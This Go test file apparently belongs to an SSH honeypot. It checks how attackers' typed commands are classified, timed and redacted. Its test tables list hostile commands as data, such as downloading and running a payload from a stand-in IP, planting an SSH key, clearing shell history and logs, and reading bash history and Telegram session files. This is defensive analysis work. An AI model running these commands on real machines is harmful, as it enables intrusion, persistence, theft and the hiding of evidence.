package main

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

func TestCoverColumns(t *testing.T) {
	for sec, want := range map[int]int{-1: 0, 0: 0, 1: 1, 19: 19, 20: 20, 21: 20, 22: 21, 30: 25, 599: len(coverEdges) - 2, 600: len(coverEdges) - 1, 90000: len(coverEdges) - 1} {
		if got := coverCol(sec); got != want {
			t.Errorf("%d s: column %d, want %d", sec, got, want)
		}
	}
}

func TestCoverFamilies(t *testing.T) {
	for cmd, want := range map[string]string{
		"uname -a": "who", "cat /etc/os-release": "who", "curl ipinfo.io/org": "who",
		"cat /proc/cpuinfo": "hw", "nvidia-smi -q": "hw", "free -m": "hw",
		"/ip cloud print": "test", "wc -c < /proc/meminfo": "test", "stat -c %s /bin/ls": "test", "grep -m1 -o hypervisor /proc/cpuinfo": "test",
		"for d in /usr/share/cowrie /opt/kippo": "test",
		"ps -ef":                                "rivals", "grep '[Mm]iner'": "rivals", "crontab -l": "rivals",
		"ls -la ~/.local/share/TelegramDesktop/tdata": "loot", "cat ~/.bash_history": "loot",
		"wget http://203.0.113.9/k": "get", "chmod +x k": "get", "chmod 777 k": "get", "./k": "get", "bash": "rest",
		"mkdir .ssh": "stay", "chpasswd": "stay", `echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys`: "stay",
		"unset HISTFILE": "wipe", "rm -rf /var/log/wtmp": "wipe",
		"make coffee":     "rest",
		"echo __SSHB_0__": "", "ec=$?": "", "done": "", "awk '{print $1}'": "", "head -c 80": "", "wc -l": "", "printf 'dockerenv='": "", "cd /tmp": "", "[ -d x ]": "", "grep name": "",
	} {
		if got := coverFam(cmd); got != want {
			t.Errorf("%q: %q, want %q", cmd, got, want)
		}
	}
}

func cellsOf(p coverPrint, l coverLay) string {
	var out []string
	for _, c := range l.Cells {
		r := p.Rows[c[0]]
		out = append(out, fmt.Sprintf("%s|%s@%d=%d/%d", r.Fam, r.Cmd, c[1], c[2], c[3]))
	}
	return strings.Join(out, "\n")
}

func TestCoverPrint(t *testing.T) {
	b := testBrain(t)
	bad := "wc: /proc/meminfo: No such file or directory"
	for i := range 2 {
		b.coverTyped(coverT0, fmt.Sprintf("198.51.100.%d", i+1), "uname -a 2>/dev/null; uname -a", "Linux", "echo A\nwc -c < /proc/meminfo\nec=$?", "A\n"+bad)
	}
	b.coverTyped(coverT0.Add(time.Hour), "198.51.100.9", "uname -a", "Linux")
	b.coverTyped(coverT0.Add(time.Hour+25*time.Minute), "198.51.100.9", "id", "uid=0(root)") // past ten minutes: the last column
	v := b.coverView(coverT0.Add(2 * time.Hour))
	last := len(coverEdges) - 1
	want := fmt.Sprintf("who|uname -a@0=3/0\nwho|id@%d=1/0\ntest|wc -c < /proc/meminfo@2=2/2", last)
	if got := cellsOf(v.Print, v.Print.coverLay); got != want {
		t.Errorf("got\n%s\nwant\n%s", got, want)
	}
	if l := v.Print.Left; l[0] != 3 || l[2] != 3 || l[3] != 1 || l[last] != 1 {
		t.Errorf("left %v", l)
	}
}

func TestCoverPrintOfOneProgram(t *testing.T) {
	b := testBrain(t)
	for i := range 4 {
		b.coverTyped(coverT0, fmt.Sprintf("198.51.100.%d", i+1), "/ip cloud print", "x", "ps", "x")
	}
	b.coverTyped(coverT0, "198.51.100.9", "id", "uid=0(root)")
	v := b.coverView(coverT0.Add(time.Hour))
	if len(v.Programs) != 1 {
		t.Fatal(v.Programs)
	}
	if got := cellsOf(v.Print, v.Programs[0].Print); got != "test|/ip cloud print@0=4/0\nrivals|ps@2=4/0" {
		t.Error(got)
	}
}

// what has no row of its own is counted, not lost
func TestCoverPrintOtherRow(t *testing.T) {
	b := testBrain(t)
	for i := range 6 {
		b.coverTyped(coverT0, "198.51.100.7", fmt.Sprintf("make thing%d", i), "")
	}
	v := b.coverView(coverT0.Add(time.Hour))
	n := 0
	for _, c := range v.Print.Cells {
		n += c[2]
	}
	if n != 6 || len(v.Print.Rows) != 3 || v.Print.Rows[2] != (coverRow{"rest", ""}) {
		t.Errorf("%d typed, rows %v", n, v.Print.Rows)
	}
}

func TestCoverPrintHidesAndLimits(t *testing.T) {
	b := testBrain(t)
	b.coverTyped(coverT0, "198.51.100.7", `echo "root:Sup3rSecretPw" | chpasswd; mysqldump --password=Sup3rSecretPw x; mysql -u root -pSup3rSecretPw; sshpass -p 'Sup3rSecretPw' ssh a@b; echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4" >> ~/.ssh/authorized_keys`, "")
	if s := fmt.Sprint(b.cover.Visits[0].Keys); strings.Contains(s, "Sup3r") || strings.Contains(s, "AAAAB3") {
		t.Error(s)
	}
	for i := range coverKeyMax + 50 {
		b.coverCmd(coverT0.Add(time.Second), "198.51.100.7", "", fmt.Sprintf("make %d", i), "")
	}
	if n := len(b.cover.Visits[0].Keys); n != coverKeyMax {
		t.Error(n)
	}
	var vs []*coverVisit
	for range coverKeyTotal/coverKeyMax + 2 {
		vs = append(vs, &coverVisit{Last: coverT0.Unix(), Keys: make([]coverKey, coverKeyMax)})
	}
	pruneKeys(vs, coverT0)
	if vs[0].Keys != nil || vs[1].Keys != nil || vs[2].Keys == nil {
		t.Error("the oldest prints should go first")
	}
	if pruneKeys(vs, coverT0.AddDate(0, 0, coverDays+2)); vs[len(vs)-1].Keys != nil {
		t.Error("an old print stays")
	}
}
